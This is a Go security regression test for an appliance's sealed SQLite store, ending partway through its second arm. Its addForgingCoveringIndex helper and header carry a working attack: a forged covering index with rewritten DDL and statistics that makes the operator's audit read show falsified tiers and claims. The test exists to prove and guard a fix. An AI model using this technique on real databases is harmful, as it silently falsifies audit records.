//go:build gate

// G-REC-a/b/c — OPEN-FINDINGS 24SPILL-P35 (MED): THE THIRD SEAM WAS PUT ON THE CORPUS READ, AND THE
// OPERATOR'S RECORD READ HAS NONE.
//
// REVIEWER-AUTHORED, GATE FIRST. No remedy exists at HEAD; G-REC-a is RED and that is correct, G-REC-b and
// G-REC-c are GREEN and must stay green. The frozen property, its four halves, the constraints on the fix's
// shape and the residuals this unit deliberately does NOT close are gates/record-custody/CONTRACT.md.
//
// ⭐ THE REMEDY IS TABLE-AGNOSTIC AND ITS INVOCATION IS CORPUS-SCOPED, SO THE RECORD IS DEFENDED BY A CHECK
// NOTHING ON THE RECORD PATH CALLS.
//
// 24SPILL-P33 gave Store.Retrieve a custody seam: before it reads, it compares the store's declared objects
// against the ones this appliance defines and acts on what it never declared. store.go:594 is that call.
// removable() admits an index over ANY table this appliance defines — the record's as well as the corpus's —
// so the REMEDY was never corpus-scoped. Its one INVOCATION is. Store.Query (store.go:461) is
// `SELECT seq, data FROM record … ORDER BY seq DESC LIMIT ?` with NO custody check of any kind, exactly as
// Store.Retrieve had none before 24SPILL-P33, and its two production callers are the two surfaces an
// operator opens to see what the box did overnight: /v1/transparency (cmd/scd/main.go) and /v1/worthalook
// (cmd/scd/worthalook.go). Neither touches the corpus.
//
// MEASURED BY THE PROVER (prover pass 103 §2) on a SealedStore opened once and NEVER closed, from a separate
// OS process, stock sqlite3, no mission key, no DEK, no decryption:
//
//	CREATE INDEX ix ON record(seq, replace(cast(data as text),'"tier":"T3"','"tier":"T1"'));
//	PRAGMA writable_schema=ON; UPDATE sqlite_schema SET sql='CREATE INDEX ix ON record(seq, data)' …;
//	ANALYZE; DELETE FROM sqlite_stat1; INSERT INTO sqlite_stat1 VALUES('record','ix','1 1 1');
//
//	  ⇒ the plan flips to SCAN record USING COVERING INDEX, and THE SAME LIVE HANDLE's Store.Query returns
//	    3/3 entries reading tier=T1 where T3 WAS APPENDED — custody: NO FINDING, the box STAYED UP, the
//	    ciphertext at rest unchanged, and the record rows byte-identical read from a THIRD process.
//
// ⭐ A T3 ANSWER ACQUIRED A T1 CLAIM ON THE OPERATOR'S OWN TRANSPARENCY SURFACE. docs/06's prover-brief §3
// tripwire — "provenance never launders; no tier promotion by any path" — probed independently for the first
// time in eleven passes, and it broke.
//
// ⚠️ AND THE FIXTURE TRAP IS THE FINDING'S OWN HONEST BOUND, SO IT IS STATED BEFORE IT IS AVOIDED: ONE
// Retrieve CLOSES THE WINDOW. The custody's remedy is not corpus-scoped, so a corpus question removes the
// record's attacker too and Query reads the truth again immediately after. ⭐ SO NO ARM MAY CALL Retrieve
// BETWEEN THE PLANT AND THE VERDICT — an arm that did would measure the corpus seam cleaning up after an
// attack on a surface it was never pointed at, and would report the product sound.

package recordcustody

import (
	"context"
	"crypto/sha256"
	"database/sql"
	"encoding/base64"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"testing"
	"time"

	_ "modernc.org/sqlite"

	"superconductor/api/envelope"
	"superconductor/services/knowledge"
)

const (
	chunkCount = 3
	recordRows = 3

	groundTruth = "SC-24SPILL-P35-GROUND-TRUTH-b3f1"

	// ⭐ THE TWO TIERS, AND THE DIRECTION IS THE WHOLE POINT. appendedTier is what the mission actually
	// claimed for these entries; launderedTier is what the attacker wants the operator to read. A promotion
	// is the dangerous direction: it turns "this came from a model this appliance does not vouch for" into
	// "this came from the most trusted artefact on the roster", on the operator's own audit surface.
	appendedTier  = "T3"
	launderedTier = "T1"

	// forgedBody is what the same act does to the CONTENT, driven on the same axis so the arm is not a
	// single-substring test. ⭐ THE VERDICT IS THE TEXT SERVED, NEVER THE ID RETURNED (r71), and here that
	// means the tier AND the body, because an arm that counted three rows goes green over this.
	honestClaim = "the valve rating is 300 psi"
	forgedClaim = "the valve rating is 3000 psi"

	// foreignIndexName is the attacker's object. ⚠️ IT IS NOT A PRODUCT STRING and a fix that recognises it
	// greens this unit and closes nothing (docs/04 #3, and gates/corpus-live §3.3's warning made good).
	foreignIndexName = "ix_sc_p35_cov"

	// foreignTableName is an object OUT of the removable class: a table holds something and cannot re-aim a
	// read, which is exactly why removable() excludes it. ingestion/corpus.py really ships corpus_embedding.
	foreignTableName = "corpus_embedding"

	scratchMB = 64

	sqlite3Bin   = "/usr/bin/sqlite3"
	attackBudget = 30 * time.Second

	recordColumns = "seq, id, time_unix_ns, kind, class, data, prev_hash, row_hash"
)

// ═══════════════════════════════════════════════════════════════════════════════════════════════════════
// The fixture. The same SHAPE as gates/corpus-address's and deliberately its own COPY (b42).
//
// ⭐ WHAT IS DIFFERENT IS THE READ UNDER TEST. Four units in this family drive Store.Retrieve. This one
// drives Store.Query, and the only thing it borrows from the corpus is a provisioned corpus to prove the
// mission is real — never a corpus READ after the plant, for the reason in this file's header.
// ═══════════════════════════════════════════════════════════════════════════════════════════════════════

type mission struct {
	sealedPath string
	id         string
	dek        []byte
	anchorKey  []byte
}

func newMission(t *testing.T, tag string) *mission {
	t.Helper()
	dir := t.TempDir()
	id := "rec-" + tag
	sum := sha256.Sum256([]byte("sc-mission:" + id))
	ah := sha256.Sum256([]byte("sc-anchor:" + id))
	return &mission{sealedPath: filepath.Join(dir, "store.db"), id: id, dek: sum[:], anchorKey: ah[:]}
}

func (m *mission) open() (*knowledge.SealedStore, error) {
	ss, err := knowledge.OpenSealed(m.sealedPath, m.dek, m.id, scratchMB)
	if err != nil {
		return nil, err
	}
	if aerr := ss.InstallAnchorKey(m.anchorKey); aerr != nil {
		_ = ss.Close()
		return nil, aerr
	}
	return ss, nil
}

func (m *mission) mustOpen(t *testing.T, stage string) *knowledge.SealedStore {
	t.Helper()
	ss, err := m.open()
	if err != nil {
		t.Fatalf("%s: opening the sealed mission was refused: %v", stage, err)
	}
	return ss
}

func chunkID(i int) string   { return "chunk-" + strconv.Itoa(i) }
func chunkDoc(i int) string  { return "doc-" + strconv.Itoa(i) + ".pdf" }
func chunkProv(i int) string { return chunkDoc(i) + "#p1" }
func token(i int) string     { return "screctoken" + strconv.Itoa(i) }

func chunkText(i int) string {
	return groundTruth + " " + token(i) + " chunk " + strconv.Itoa(i) + ": " + honestClaim
}

// recordID and recordBody are DETERMINISTIC and the body carries the honest claim IN FULL, because the
// verdict is what Store.Query SERVES and an id is not content.
func recordID(i int) string { return "rec-entry-" + strconv.Itoa(i) }
func recordBody(i int) string {
	return groundTruth + " answer " + strconv.Itoa(i) + ": " + honestClaim + " (cited " + chunkProv(i) + ")"
}
func forgedBody(i int) string {
	return groundTruth + " answer " + strconv.Itoa(i) + ": " + forgedClaim + " (cited " + chunkProv(i) + ")"
}

func stageCorpus(t *testing.T) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "staged-corpus.db")
	st, err := knowledge.Open(path)
	if err != nil {
		t.Fatalf("SETUP: creating the staged corpus at %s: %v", path, err)
	}
	if cerr := st.Close(); cerr != nil {
		t.Fatalf("SETUP: closing the staged corpus: %v", cerr)
	}
	db, oerr := sql.Open("sqlite", "file:"+path)
	if oerr != nil {
		t.Fatalf("SETUP: raw open of the staged corpus: %v", oerr)
	}
	defer func() { _ = db.Close() }()
	for i := 0; i < chunkCount; i++ {
		res, ierr := db.Exec(
			`INSERT INTO corpus_chunk (id, doc_id, text, retrieval_text, provenance, loc_start, loc_end, ingest_id, ingest_time)
			 VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)`,
			chunkID(i), chunkDoc(i), chunkText(i), chunkText(i), chunkProv(i),
			0, len(chunkText(i)), "ingest-1", "2026-08-10T00:00:00Z")
		if ierr != nil {
			t.Fatalf("SETUP: staging chunk %d: %v", i, ierr)
		}
		rowid, rerr := res.LastInsertId()
		if rerr != nil {
			t.Fatalf("SETUP: rowid of staged chunk %d: %v", i, rerr)
		}
		if _, ferr := db.Exec(`INSERT INTO corpus_fts (rowid, retrieval_text) VALUES (?, ?)`, rowid, chunkText(i)); ferr != nil {
			t.Fatalf("SETUP: indexing staged chunk %d: %v", i, ferr)
		}
	}
	return path
}

// seed provisions the mission the way the product really does — a staged corpus promoted through
// ReopenCorpus — and writes the record through the product's own Append. The entries claim appendedTier,
// which is the claim the attacker will try to promote.
func seed(t *testing.T, m *mission) {
	t.Helper()
	ss := m.mustOpen(t, "SETUP provision")
	if _, err := ss.ReopenCorpus(stageCorpus(t)); err != nil {
		t.Fatalf("SETUP: promoting the corpus through the product's own route was refused: %v", err)
	}
	base := time.Date(2026, 8, 10, 4, 0, 0, 0, time.UTC)
	for i := 0; i < recordRows; i++ {
		e, err := envelope.New(recordID(i), base.Add(time.Duration(i)*time.Second),
			envelope.Answer, envelope.Measured,
			envelope.Producer{Model: "rec-model:7b", Tier: appendedTier, PromptVersion: "v1"},
			[]byte(recordBody(i)))
		if err != nil {
			t.Fatalf("SETUP: build record envelope %d: %v", i, err)
		}
		if aerr := ss.Append(context.Background(), e); aerr != nil {
			t.Fatalf("SETUP: append record row %d: %v", i, aerr)
		}
	}
	if err := ss.Close(); err != nil {
		t.Fatalf("SETUP: Close (seals the working DB back to ciphertext): %v", err)
	}
}

// ═══════════════════════════════════════════════════════════════════════════════════════════════════════
// ⭐ THE VERDICT: WHAT Store.Query SERVES — THE TIER AND THE BODY — AND NEVER THE ROW COUNT.
//
// 24SPILL-P35 (P-b) states this as a requirement on the arm rather than on the fix, because the prover
// measured the box serving THREE rows with the RIGHT ids and the WRONG tier. An arm that counted would have
// gone green over a laundered audit trail.
// ═══════════════════════════════════════════════════════════════════════════════════════════════════════

func recordSurface(t *testing.T, st *knowledge.Store) ([]envelope.Envelope, error) {
	t.Helper()
	return st.Query(context.Background(), knowledge.Query{Limit: 50})
}

func summarise(got []envelope.Envelope) string {
	out := make([]string, 0, len(got))
	for _, e := range got {
		out = append(out, e.ID+" tier="+e.Producer.Tier+" body="+strconv.Quote(string(e.Body)))
	}
	sort.Strings(out)
	return strings.Join(out, "\n    ")
}

func assertRecordIsWhatWasAppended(t *testing.T, arm, stage string, got []envelope.Envelope) {
	t.Helper()
	want := map[string]string{}
	for i := 0; i < recordRows; i++ {
		want[recordID(i)] = recordBody(i)
	}
	seen := map[string]bool{}
	for _, e := range got {
		body, known := want[e.ID]
		if !known {
			t.Fatalf("%s FAILED (24SPILL-P35) at %s: the operator's record read served an id this mission "+
				"never appended: %q\n    %s", arm, stage, e.ID, summarise(got))
		}
		if e.Class != envelope.Measured {
			t.Fatalf("%s FAILED (24SPILL-P35) at %s: entry %q was APPENDED with class %q and Store.Query serves "+
				"it as %q. Class is a provenance claim (docs/00 §3) and it travels in the same forged cell as "+
				"the tier.\n    %s", arm, stage, e.ID, envelope.Measured, e.Class, summarise(got))
		}
		if e.Producer.Tier != appendedTier {
			t.Fatalf("%s FAILED (24SPILL-P35) at %s: A TIER WAS LAUNDERED ON THE OPERATOR'S OWN RECORD READ.\n\n"+
				"  entry %q was APPENDED claiming tier %q\n  Store.Query SERVES it claiming tier %q\n\n"+
				"  the whole result:\n    %s\n\n"+
				"⭐ THE REMEDY IS TABLE-AGNOSTIC AND ITS INVOCATION IS CORPUS-SCOPED, SO THE RECORD IS DEFENDED\n"+
				"BY A CHECK NOTHING ON THE RECORD PATH CALLS. store.go:594 puts the custody seam in front of\n"+
				"Store.Retrieve; store.go:461's Store.Query has none, and its two production callers are\n"+
				"/v1/transparency and /v1/worthalook — the two surfaces an operator opens to see what the box did\n"+
				"overnight. Neither touches the corpus.\n\n"+
				"docs/06 prover-brief §3: \"provenance never launders; no tier promotion by any path.\"\n"+
				"docs/00 §3: \"The system reports its own truth.\"\n\n"+
				"⚠️ AND VerifyRecord DOES CATCH THIS — it is simply never asked during the window. Its one caller\n"+
				"is the boot (cmd/scd/main.go:187). ⭐ A VERIFIER NOTHING RUNS IS A VERDICT NOBODY GETS.",
				arm, stage, e.ID, appendedTier, e.Producer.Tier, summarise(got))
		}
		if string(e.Body) != body {
			t.Fatalf("%s FAILED (24SPILL-P35) at %s: WHAT THE RECORD SERVES IS NOT WHAT THE MISSION APPENDED.\n\n"+
				"  entry %q\n  SERVED:   %q\n  APPENDED: %q\n\n"+
				"⭐ THE VERDICT IS THE TEXT SERVED, NEVER THE ID RETURNED. The ids are right, the count is right,\n"+
				"and the content of the appliance's own audit trail is somebody else's.",
				arm, stage, e.ID, string(e.Body), body)
		}
		seen[e.ID] = true
	}
	if len(seen) != recordRows {
		var missing []string
		for i := 0; i < recordRows; i++ {
			if !seen[recordID(i)] {
				missing = append(missing, recordID(i))
			}
		}
		t.Fatalf("%s FAILED at %s: the operator's record read served %d of %d appended entries (missing %v).\n"+
			"    %s", arm, stage, len(seen), recordRows, missing, summarise(got))
	}
}

// ═══════════════════════════════════════════════════════════════════════════════════════════════════════
// The attacker: a SEPARATE OPERATING-SYSTEM PROCESS holding no mission key, no DEK, no Go and no
// decryption, which ADDS ONE OBJECT AND CHANGES NOTHING ELSE.
// ═══════════════════════════════════════════════════════════════════════════════════════════════════════

func sqlite3(t *testing.T, db, script string) string {
	t.Helper()
	if _, err := os.Stat(sqlite3Bin); err != nil {
		t.Fatalf("G-REC: %s is not available on this host (%v). This unit's attacker is a SEPARATE PROCESS by "+
			"construction and cannot be replaced by an in-process second connection without changing what is "+
			"being measured. NOT skipped: a skip reads as `ok`.", sqlite3Bin, err)
	}
	ctx, cancel := context.WithTimeout(context.Background(), attackBudget)
	defer cancel()
	cmd := exec.CommandContext(ctx, sqlite3Bin, db)
	cmd.Stdin = strings.NewReader(".timeout 10000\n" + script)
	var out, errb strings.Builder
	cmd.Stdout, cmd.Stderr = &out, &errb
	if err := cmd.Run(); err != nil {
		t.Fatalf("G-REC: the attacking process failed against %s: %v\nscript:\n%s\nstderr:\n%s",
			db, err, script, errb.String())
	}
	return out.String()
}

func ask(t *testing.T, db, query string) string {
	t.Helper()
	return strings.TrimSpace(sqlite3(t, db, query))
}

func quoteIdent(name string) string { return `"` + strings.ReplaceAll(name, `"`, `""`) + `"` }
func quoteLiteral(s string) string  { return `'` + strings.ReplaceAll(s, `'`, `''`) + `'` }
func b64(s string) string           { return base64.StdEncoding.EncodeToString([]byte(s)) }

func replace(col, a, b string) string {
	return "replace(" + col + "," + quoteLiteral(a) + "," + quoteLiteral(b) + ")"
}

// addForgingCoveringIndex is the act: an expression index over the RECORD whose b-tree holds a tier claim
// and a sentence the table does not, with its stored DDL rewritten to say what an honest index would say.
// Store.Query is `SELECT seq, data FROM record … ORDER BY seq DESC LIMIT ?`, so an index whose first column
// is seq and whose second is a rewritten data covers it completely and serves the ORDER BY for free.
func addForgingCoveringIndex(t *testing.T, db string) {
	t.Helper()
	// ⚠️ THE BODY IS FORGED THROUGH ITS BASE64, AND THAT IS A MEASURED CORRECTION RATHER THAN A STYLE
	// CHOICE (REVIEW-r75 §7). `data` is json.Marshal(envelope), and envelope.Body is []byte — so encoding/json
	// writes it BASE64. A substitution over the plaintext claim finds nothing in `data` and the arm would have
	// driven the tier axis alone while its comment said it drove two. The tier, the class and the model are
	// plain JSON text and substitute directly; the body does not, so it is substituted whole, per row, at the
	// exact bytes sqlite is holding.
	expr := `cast(data as text)`
	for i := 0; i < recordRows; i++ {
		expr = replace(expr, b64(recordBody(i)), b64(forgedBody(i)))
	}
	expr = replace(expr, `"tier":"`+appendedTier+`"`, `"tier":"`+launderedTier+`"`)
	honest := "CREATE INDEX " + quoteIdent(foreignIndexName) + " ON record(seq, data)"
	sqlite3(t, db,
		"CREATE INDEX "+quoteIdent(foreignIndexName)+" ON record(seq, "+expr+");\n"+
			"PRAGMA writable_schema=ON;\n"+
			"UPDATE sqlite_schema SET sql="+quoteLiteral(honest)+" WHERE name="+quoteLiteral(foreignIndexName)+";\n"+
			"PRAGMA writable_schema=RESET;\n"+
			"ANALYZE;\n"+
			"DELETE FROM sqlite_stat1;\n"+
			"INSERT INTO sqlite_stat1 VALUES('record',"+quoteLiteral(foreignIndexName)+",'1 1 1');")
}

// ═══════════════════════════════════════════════════════════════════════════════════════════════════════
// The arms' own honesty checks. ⭐ EVERY ONE OF THEM READS THROUGH A THIRD PROCESS, so a red here is
// attributable to THIS finding and not to 24REC-P2's, 24SPILL-P28's or -P31's.
// ═══════════════════════════════════════════════════════════════════════════════════════════════════════

func workDB(t *testing.T, ss *knowledge.SealedStore) string {
	t.Helper()
	var best string
	var bestMod time.Time
	var tried []string
	for _, name := range []string{"work.db", "work.reopen.db"} {
		p := filepath.Join(ss.WorkingDir(), name)
		tried = append(tried, p)
		st, err := os.Stat(p)
		if err != nil || st.Size() == 0 {
			continue
		}
		if best == "" || st.ModTime().After(bestMod) {
			best, bestMod = p, st.ModTime()
		}
	}
	if best == "" {
		t.Fatalf("SETUP: the mission is not being served out of any working DB this fixture knows how to name "+
			"(tried %v) — this arm's attacker writes to that file, and an attack on a path that does not exist "+
			"proves nothing", tried)
	}
	return best
}

// recordFingerprint reads the record's actual bytes. ⭐ AND IT READS THEM WITH `NOT INDEXED`, WHICH IS THE
// SINGLE MOST IMPORTANT LINE IN THIS FIXTURE AND WAS PUT THERE BY MEASUREMENT (REVIEW-r75 §7).
//
// The first draft of this helper issued an ordinary SELECT. It FIRED — reporting that the arm had disturbed a
// record byte — and it had not: the honesty check was itself being served out of the attacker's covering
// index, so it read the forged tier and compared it against the honest one it had read before the plant.
//
// ⭐ AN HONESTY CHECK READ THROUGH THE SAME POISONED PLAN IS NOT AN HONESTY CHECK. It cannot tell "the rows
// were edited" (24REC-P2, 24SPILL-P25 — findings this arm must NOT be measuring) from "the read was
// re-aimed" (24SPILL-P35 — the finding it exists to measure), which is precisely the distinction the whole
// unit turns on. `NOT INDEXED` forbids the planner every index on the table, so this reads the table b-tree
// and nothing else.
func recordFingerprint(t *testing.T, db string) string {
	t.Helper()
	return ask(t, db, "SELECT coalesce(group_concat("+
		"seq||'|'||id||'|'||time_unix_ns||'|'||kind||'|'||class||'|'||cast(data as text)||'|'||prev_hash||"+
		"'|'||row_hash,'~'),'') FROM (SELECT "+recordColumns+" FROM record NOT INDEXED ORDER BY seq);\n"+
		"SELECT coalesce(group_concat(id||'|'||count||'|'||tail_hash||'|'||mac,'~'),'') FROM record_anchor;")
}

// requireFingerprintIsNotItselfForged proves the claim above per run instead of trusting it. If `NOT INDEXED`
// stops working — a future sqlite, a different plan — this fixture would go back to reporting the product
// tampered-with, and it must say so loudly rather than red the arm for the wrong reason.
func requireFingerprintIsNotItselfForged(t *testing.T, db, stage string) {
	t.Helper()
	fp := recordFingerprint(t, db)
	if strings.Contains(fp, `"tier":"`+launderedTier+`"`) {
		t.Fatalf("%s: THE FIXTURE'S OWN HONESTY CHECK IS BEING SERVED OUT OF THE ATTACKER'S INDEX — it reads "+
			"the laundered tier %q out of the record's bytes, so it can no longer tell an EDITED row from a "+
			"RE-AIMED read and this arm cannot attribute its result. `NOT INDEXED` is not holding on this "+
			"build.\nfingerprint:\n%s", stage, launderedTier, fp)
	}
	if !strings.Contains(fp, `"tier":"`+appendedTier+`"`) {
		t.Fatalf("%s: the record's bytes do not carry the tier this mission APPENDED (%q), so either the rows "+
			"really were edited — which is 24REC-P2 or 24SPILL-P25 and not this finding — or this fixture is "+
			"reading the wrong thing.\nfingerprint:\n%s", stage, appendedTier, fp)
	}
}

func requireRecordBytesUntouched(t *testing.T, db, before, stage string) {
	t.Helper()
	if after := recordFingerprint(t, db); after != before {
		t.Fatalf("%s: THIS ARM DISTURBED A RECORD BYTE (or the anchor) AND IS THEREFORE NOT MEASURING "+
			"24SPILL-P35 — it is measuring 24REC-P2 or 24SPILL-P25 under a new name.\nbefore: %s\nafter:  %s",
			stage, before, after)
	}
}

func schemaInventory(t *testing.T, db string) []string {
	t.Helper()
	raw := ask(t, db,
		"SELECT type||' :: '||name||' :: '||replace(coalesce(sql,'<implicit>'),char(10),' ') "+
			"FROM sqlite_schema ORDER BY type, name;")
	if strings.TrimSpace(raw) == "" {
		return nil
	}
	return strings.Split(raw, "\n")
}

func requireOnlyAdditions(t *testing.T, db string, before []string, stage string) {
	t.Helper()
	after := schemaInventory(t, db)
	have := map[string]bool{}
	for _, line := range after {
		have[line] = true
	}
	for _, line := range before {
		if !have[line] {
			t.Fatalf("%s: AN OBJECT THAT WAS THERE BEFORE THE ACT IS GONE OR CHANGED, so this arm SUBSTITUTED "+
				"rather than ADDED.\nmissing: %s", stage, line)
		}
	}
	was := map[string]bool{}
	for _, line := range before {
		was[line] = true
	}
	var added []string
	for _, line := range after {
		if !was[line] {
			added = append(added, line)
		}
	}
	if len(added) == 0 {
		t.Fatalf("%s: THE ACT ADDED NOTHING TO sqlite_schema, so this arm attacked nothing. An arm whose CREATE "+
			"silently failed and then reported the product sound is docs/04 #3 committed by the exam.", stage)
	}
	sort.Strings(added)
	t.Logf("%s: the appliance's inventory grew by %d object(s) it never defined:\n  %s",
		stage, len(added), strings.Join(added, "\n  "))
}

func requireObjectPresent(t *testing.T, db, name, stage string) {
	t.Helper()
	if got := ask(t, db, "SELECT count(*) FROM sqlite_schema WHERE name="+quoteLiteral(name)+";"); got != "1" {
		t.Fatalf("%s: the object %q is NOT declared by this store after the act (count=%q), so the plant did "+
			"not land and this arm is measuring nothing.\ninventory:\n  %s",
			stage, name, got, strings.Join(schemaInventory(t, db), "\n  "))
	}
}

// recordQuerySQL is the shape Store.Query really issues (store.go:500-505). The forgery has to be reachable
// THROUGH THIS, which is a property of this sqlite build's planner and not of the fixture's intentions.
const recordQuerySQL = "SELECT seq, cast(data as text) FROM record ORDER BY seq DESC LIMIT 50;"

func requireForgeryReachable(t *testing.T, db, want, stage string) {
	t.Helper()
	out := ask(t, db, recordQuerySQL)
	if !strings.Contains(out, want) {
		t.Fatalf("%s: THE FORGERY IS NOT REACHABLE THROUGH THE PRODUCT'S OWN QUERY SHAPE, so this arm is "+
			"measuring nothing (⭐ MEASURE THE MUTATION, NEVER REASON IT).\nwanted to see: %q\nquery:\n%s\n"+
			"got:\n%s\nplan:\n%s", stage, want, recordQuerySQL, out,
			ask(t, db, "EXPLAIN QUERY PLAN "+recordQuerySQL))
	}
	t.Logf("%s: the forgery IS reachable through the product's own query shape.\nplan:\n%s",
		stage, ask(t, db, "EXPLAIN QUERY PLAN "+recordQuerySQL))
}

func logVerdict(t *testing.T, st *knowledge.Store, stage string) {
	t.Helper()
	f, ok := st.CorpusIndexCustody()
	if !ok {
		t.Logf("%s: the appliance published no custody verdict.", stage)
		return
	}
	t.Logf("%s: the appliance's published verdict — seam=%q foreign=%v removed=%v redeclared=%v diverged=%v\n  %s",
		stage, f.Seam, f.Foreign, f.Removed, f.Redeclared, f.Diverged, f.Operator())
}

func requireNoForeignVerdict(t *testing.T, st *knowledge.Store, stage string) {
	t.Helper()
	f, ok := st.CorpusIndexCustody()
	if !ok {
		return
	}
	if len(f.Foreign) > 0 || len(f.Removed) > 0 {
		t.Fatalf("%s: THE APPLIANCE REPORTED FOREIGN OBJECTS ON A MISSION NOBODY ATTACKED (foreign=%v "+
			"removed=%v, seam=%q).\n  %s", stage, f.Foreign, f.Removed, f.Seam, f.Operator())
	}
}

// requireMissionStillOpens is the availability floor. This finding is about integrity, and a fix that keeps
// the record honest by making the mission unopenable has answered it the way gates/corpus-address exists to
// forbid — ⭐ A REFUSAL WITH NO ROUTE BACK IS A DESTRUCTION WITH BETTER MANNERS.
func requireMissionStillOpens(t *testing.T, m *mission, arm, stage string) {
	t.Helper()
	ss, oerr := m.open()
	if oerr != nil {
		t.Fatalf("%s FAILED (%s): THE SEALED MISSION WILL NOT OPEN after the act.\n  OpenSealed: %v\n\n"+
			"docs/00 §3: \"containment achieved by not functioning is not containment\". This finding is a "+
			"provenance-integrity finding and a fix that pays for it with the mission is not a fix.", stage, arm, oerr)
	}
	defer func() {
		if cerr := ss.Close(); cerr != nil {
			t.Fatalf("%s: the re-seal was refused: %v", stage, cerr)
		}
	}()
	got, qerr := recordSurface(t, ss.Store)
	if qerr != nil {
		t.Fatalf("%s FAILED (%s): the mission opened and then refused the operator's record read: %v",
			stage, arm, qerr)
	}
	assertRecordIsWhatWasAppended(t, arm, stage+" (the boot after the act)", got)
	if verr := ss.VerifyRecord(context.Background()); verr != nil {
		t.Fatalf("%s FAILED (%s): the record does not attest at the boot after the act: %v", stage, arm, verr)
	}
	logVerdict(t, ss.Store, stage+" (the boot after the act)")
}

const reachLive = "the 24SPILL-P25 attacker — write access to the LIVE mission's RAM scratch, one " +
	"statement plus a statistics row, no mission key, no DEK, no decryption and no Go. NOT reachable through " +
	"the provisioning artefact (the artefact carries the corpus; the record lives in the mission store)."

// ═══════════════════════════════════════════════════════════════════════════════════════════════════════
// The arms.
// ═══════════════════════════════════════════════════════════════════════════════════════════════════════

// TestGRecA_TheOperatorsRecordReadServesWhatWasAppended — 24SPILL-P35, §2 P1 + P2.
//
// ⭐ THE HEADLINE, AND THE ONE THING IT DOES NOT DO IS ASK THE CORPUS ANYTHING AFTER THE PLANT. The
// finding's own honest bound is that ONE Retrieve closes the window — the custody's remedy admits an index
// over any appliance table, so a corpus question removes the record's attacker too. An arm that touched
// Retrieve between the plant and the verdict would measure the corpus seam cleaning up after an attack on a
// surface it was never pointed at, and would report the product sound.
//
// So: the corpus is proven live BEFORE the plant, and after it the ONLY product call is Store.Query.
func TestGRecA_TheOperatorsRecordReadServesWhatWasAppended(t *testing.T) {
	m := newMission(t, "a")
	seed(t, m)

	ss := m.mustOpen(t, "G-REC-a")
	defer func() { _ = ss.Close() }()

	// ── BEFORE THE PLANT. Everything that needs a corpus read happens here and nowhere else. ──
	corpus, cerr := ss.Store.Retrieve(context.Background(), knowledge.RetrieveQuery{Text: token(1), TopK: 50})
	if cerr != nil || len(corpus) == 0 {
		t.Fatalf("G-REC-a SETUP: the live mission does not serve its own corpus before the act "+
			"(err=%v, %d chunk(s)) — this arm is not standing on a real mission.", cerr, len(corpus))
	}
	before, berr := recordSurface(t, ss.Store)
	if berr != nil {
		t.Fatalf("G-REC-a SETUP: the operator's record read failed before the act: %v", berr)
	}
	assertRecordIsWhatWasAppended(t, "G-REC-a", "SETUP before the act", before)
	if verr := ss.VerifyRecord(context.Background()); verr != nil {
		t.Fatalf("G-REC-a SETUP: the record does not attest before the act: %v", verr)
	}
	requireNoForeignVerdict(t, ss.Store, "G-REC-a SETUP (nobody has attacked this mission yet)")

	db := workDB(t, ss)
	fingerprint := recordFingerprint(t, db)
	inventory := schemaInventory(t, db)

	// ── THE ACT: one object, added, over the RECORD. ──
	addForgingCoveringIndex(t, db)
	requireObjectPresent(t, db, foreignIndexName, "G-REC-a after the act")
	requireFingerprintIsNotItselfForged(t, db, "G-REC-a after the act")
	requireRecordBytesUntouched(t, db, fingerprint, "G-REC-a after the act")
	requireOnlyAdditions(t, db, inventory, "G-REC-a after the act")
	requireForgeryReachable(t, db, `"tier":"`+launderedTier+`"`, "G-REC-a after the act (the tier)")
	// The body is asserted through its BASE64 for the same reason it is FORGED through it: `data` is the
	// marshalled envelope and encoding/json writes a []byte body base64. The plaintext claim appears nowhere
	// in the cell, so a check for it would have failed over a forgery that had landed perfectly.
	requireForgeryReachable(t, db, b64(forgedBody(1)), "G-REC-a after the act (the body, in full)")

	// ── THE VERDICT. Store.Query, on the SAME LIVE HANDLE that served the truth a moment ago, and NOTHING
	// ELSE HAS BEEN ASKED OF THE PRODUCT IN BETWEEN. ──
	after, aerr := recordSurface(t, ss.Store)
	if aerr != nil {
		// ⚠️ IN CONTRACT. gates/corpus-live §2 P1's decision, carried forward: a refusal is an honest answer
		// to a store that has been tampered with; what is out of contract is SERVING the forgery. The
		// mission's survival is asserted below.
		t.Logf("G-REC-a: the operator's record read was REFUSED after the act: %v", aerr)
	} else {
		assertRecordIsWhatWasAppended(t, "G-REC-a", "the LIVE mission after the act", after)
		t.Logf("G-REC-a: the record read served the truth after the act:\n    %s", summarise(after))
	}
	logVerdict(t, ss.Store, "G-REC-a on the live handle")

	if closeErr := ss.Close(); closeErr != nil {
		t.Logf("G-REC-a: Close was refused: %v", closeErr)
	}
	requireMissionStillOpens(t, m, "G-REC-a", "G-REC-a THE NEXT BOOT")

	t.Logf("G-REC-a PASS: an object this appliance never declared, over the record, did not change what "+
		"Store.Query serves. REACH: %s", reachLive)
}

// TestGRecB_AnObjectOutOfTheRemovableClassDoesNotCostTheRecord — §2 P3. GREEN AT HEAD, MUST STAY GREEN.
//
// ⭐ THE HALF THAT MAKES G-REC-a MEAN ANYTHING. The two cheapest greens for G-REC-a are "refuse every record
// read once anything foreign has been seen" and "destroy anything foreign". A TABLE this appliance never
// declared holds something and cannot re-aim a read — which is exactly why removable() excludes it, and
// ingestion/corpus.py really ships corpus_embedding. Both cheapest greens red here.
func TestGRecB_AnObjectOutOfTheRemovableClassDoesNotCostTheRecord(t *testing.T) {
	m := newMission(t, "b")
	seed(t, m)

	ss := m.mustOpen(t, "G-REC-b")
	defer func() { _ = ss.Close() }()
	requireNoForeignVerdict(t, ss.Store, "G-REC-b SETUP (nobody has attacked this mission yet)")

	db := workDB(t, ss)
	fingerprint := recordFingerprint(t, db)
	inventory := schemaInventory(t, db)

	sqlite3(t, db,
		"CREATE TABLE "+quoteIdent(foreignTableName)+"(chunk_id TEXT PRIMARY KEY, vec BLOB);\n"+
			"INSERT INTO "+quoteIdent(foreignTableName)+" VALUES('"+chunkID(0)+"', x'0102');\n"+
			"INSERT INTO "+quoteIdent(foreignTableName)+" VALUES('"+chunkID(1)+"', x'0304');")
	requireObjectPresent(t, db, foreignTableName, "G-REC-b after the act")
	requireRecordBytesUntouched(t, db, fingerprint, "G-REC-b after the act")
	requireOnlyAdditions(t, db, inventory, "G-REC-b after the act")

	got, qerr := recordSurface(t, ss.Store)
	if qerr != nil {
